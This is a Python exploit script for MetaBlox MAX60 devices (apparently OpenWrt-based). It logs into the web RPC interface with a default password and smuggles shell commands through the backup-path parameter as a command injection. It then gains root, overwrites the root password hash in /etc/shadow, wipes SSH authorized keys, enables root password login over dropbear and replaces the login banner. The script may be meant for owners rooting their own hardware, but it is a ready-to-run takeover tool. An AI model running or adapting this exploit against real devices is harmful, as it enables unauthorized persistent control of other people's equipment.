#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# max60-pwn.py
#
#   python max60-pwn.py <IP>
#   python max60-pwn.py <IP> <password>

import hashlib
import json
import sys
import time
import urllib.error
import urllib.request

USER = "admin"
PASSWORD = "CheckItOnYourMiner"
SHADOW_HASH = "$6$5tLmHc9kQzR2xwVa$ZYqTIEEJHIS887bzHBrhTEzJmBfgUoCiBMB67VQwNL..wNhbg7GsLmtc50DMv/tzDvQCryi4CgDpH1oWIc6jb/"

_MAP = '\u2800\u2801\u2802\u2803\u2805\u2806\u2807\u2808\u2809\u280a\u280b\u280c\u280f\u2810\u2818\u2819\u281b\u281f\u2820\u2829\u282f\u2837\u2838\u2839\u283b\u283d\u283e\u283f\u2840\u2844\u2847\u2848\u284b\u284e\u284f\u2859\u285b\u285f\u2864\u2874\u2876\u287e\u287f\u2880\u2888\u2889\u288f\u2899\u289d\u28a0\u28a9\u28b0\u28b8\u28b9\u28bb\u28bf\u28c0\u28c1\u28c4\u28c9\u28cb\u28cd\u28cf\u28d2\u28db\u28dd\u28e0\u28e4\u28e5\u28e6\u28e7\u28eb\u28f0\u28f1\u28f3\u28f4\u28f5\u28f6\u28f7\u28f8\u28fb\u28fc\u28fd\u28fe\u28ff'
_TOK = ('u5K$<(X$u6', 'u1<$1$)$"$!+($1$<$u2', 'u.K$-$!$3$#$,$!)L$i$l$f$[$!$($8$u0', 'u-O$%$L$l$#$!(Y$c$l$t$u(o$[$!$W$u.', 'u,K$!$l$u6!%W$u-', 'u,"$r$u7>$!$/$u-', 'u,!$u8f$!%W$u,', 'u,!$u/K$2$)$Z$d$>$!$:$<$u$!%r$u,', 'u,>$u\'o$f$G$($)$9$X$$$!%.$E$)%!$L$=$L$l$=$+$"$V$u*', "u,o$0$\\$u$@$N$^$!%Y$>$u$o$=$R$l$u$`$h$s$u'?$!%r$u*", 'u,>$U$u(o$t$u(J$Q$q$u(2$1$$$c$T$u+', "u-r$u-K$2$6$&$0$u&K$'$!&j$u,", "u6_$4$L$!%i$u&C$!'M$s$u,", 'u.g$W$u+g$o$;$5$)%A$!(U$u-', 'u/B$X$u&K$P$]$\\%Y$!&L$u$!(t$u-', 'u0[$0$<$u(e$d&l$2$"$!\'7$u.', 'u1o$[$($9$X$u&F$1%+$!*/$X$u,', 'u3g$d%@$)$"$!0D$X$u*', 'u2F$"$X$u%o$n$d$!)=$!*0$9$u(', 'u0F$m$$$!$($X$u\'"$!%c$I$*$!.S$b$a$<$', "u0k$C$!'0$X$u%o$t$H$+$!/3$=$W$u%", "u1'$!)0$1$<$+$!0#$!$+$p$u%")
_FOOT = (' -----------------------------------------------------', ' OpenWrt SNAPSHOT, r0+27032-09f8cf1bce', ' -----------------------------------------------------')

def _brand():
    art = []
    for row in _TOK:
        line = []
        i = 0
        while i < len(row):
            line.append(_MAP[ord(row[i]) - 33] * (ord(row[i + 1]) - 35))
            i += 2
        art.append("".join(line))
    art += list(_FOOT)
    return "\n".join(art) + "\n"


class Max60Pwn:
    def __init__(self, ip, user=USER, password=PASSWORD, port=80):
        self.base = "http://%s:%d" % (ip, port)
        self.user = user
        self.pw = password
        self.sid = None

    def rpc(self, method, params, timeout=15, retries=4):
        body = json.dumps({"method": method, "params": params}).encode()
        last = None
        for attempt in range(retries):
            try:
                req = urllib.request.Request(
                    self.base + "/oui-rpc", data=body,
                    headers={"Content-Type": "application/json",
                             "User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=timeout) as r:
                    return r.read().decode("utf-8", "replace")
            except urllib.error.HTTPError as e:
                return "<HTTP %d>" % e.code
            except Exception as e:
                last = e
                time.sleep(2 + attempt * 2)
        raise RuntimeError("oui-rpc connection failed: %s" % last)

    def login(self):
        ch = self.rpc("challenge", {"username": self.user})
        try:
            nonce = json.loads(ch)["nonce"]
        except Exception:
            raise RuntimeError("challenge request failed: %s" % ch[:200])
        h1 = hashlib.md5(("%s:%s" % (self.user, self.pw)).encode()).hexdigest()
        h2 = hashlib.md5(("%s:%s" % (h1, nonce)).encode()).hexdigest()
        res = self.rpc("login", {"username": self.user, "password": h2})
        try:
            sid = json.loads(res)["sid"]
        except Exception:
            raise RuntimeError("Login failed (bad username/password?): %s" % res[:200])
        self.sid = sid

    def shell(self, cmd):
        payload = "x 2>/dev/null; " + cmd + " 2>&1; #"
        for _ in range(3):
            raw = self.rpc("call", [self.sid, "system", "list_backup",
                                    {"path": payload}])
            if raw.startswith("<HTTP 4"):
                self.login()
                continue
            try:
                j = json.loads(raw)
                res = j.get("result") or {}
                if "files" in res:
                    return res["files"]
            except Exception:
                continue
        raise RuntimeError("Command execution failed: %s" % raw[:200])


    def write_file(self, path, data):
        req = urllib.request.Request(
            self.base + "/oui-upload?sid=" + self.sid + "&path=" + path,
            data=data, method="POST",
            headers={"Content-Type": "application/octet-stream",
                     "User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.read().decode("utf-8", "replace")

    def persist_root(self):
        ts = self.shell("date +%Y%m%d-%H%M%S").strip()
        self.shell("cp /etc/shadow /root/shadow.bak.%s" % ts)
        self.shell("cp /etc/config/dropbear /root/dropbear.config.bak.%s" % ts)
        self.shell("cp /etc/dropbear/authorized_keys /root/authorized_keys.bak.%s 2>/dev/null || true" % ts)

        self.shell("sed -i 's|^root:[^:]*|root:%s|' /etc/shadow" % SHADOW_HASH)

        self.shell("> /etc/dropbear/authorized_keys")

        self.shell("uci -q delete dropbear.@dropbear[0].X || true; "
                   "uci set dropbear.@dropbear[0].PasswordAuth='on'; "
                   "uci set dropbear.@dropbear[0].RootPasswordAuth='on'; "
                   "uci set dropbear.@dropbear[0].Port='22'; "
                   "for i in 1 2 3 4 5; do uci -q delete dropbear.@dropbear[1] || break; done; "
                   "uci commit dropbear")

        self.shell("/etc/init.d/dropbear restart")

        try:
            self.write_file("/etc/banner", _brand().encode("utf-8"))
        except Exception:
            pass


def main():
    args = sys.argv[1:]
    if len(args) >= 1 and args[0] not in ("-h", "--help"):
        ip = args[0]
        pw = args[1] if len(args) > 1 else PASSWORD
    else:
        print("usage: max60-pwn.py <IP> [password]")
        sys.exit(1)

    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

    print("[+] MetaBlox MAX60 privilege escalation")
    pwn = Max60Pwn(ip, USER, pw)

    pwn.login()

    proof = pwn.shell("id")
    if "uid=0" not in proof:
        print("[!] No root; aborting")
        sys.exit(1)

    pwn.persist_root()

    print("\n[+] Persistent root established")
    print("[+] The root password has been overwritten as explained in the README")


if __name__ == "__main__":
    try:
        main()
    except RuntimeError as e:
        try:
            sys.stderr.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass
        print("[!] Aborted: %s" % e)
        sys.exit(1)
